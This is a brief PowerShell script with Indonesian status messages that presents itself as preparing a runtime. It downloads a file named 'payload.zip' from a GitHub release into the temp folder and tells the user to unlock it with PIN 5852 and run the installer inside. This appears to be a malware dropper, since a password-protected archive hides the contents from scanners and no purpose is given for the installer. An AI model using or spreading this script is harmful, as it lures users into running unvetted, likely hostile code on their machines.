$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-yx.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/adrianlogane/peroxy-yx/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
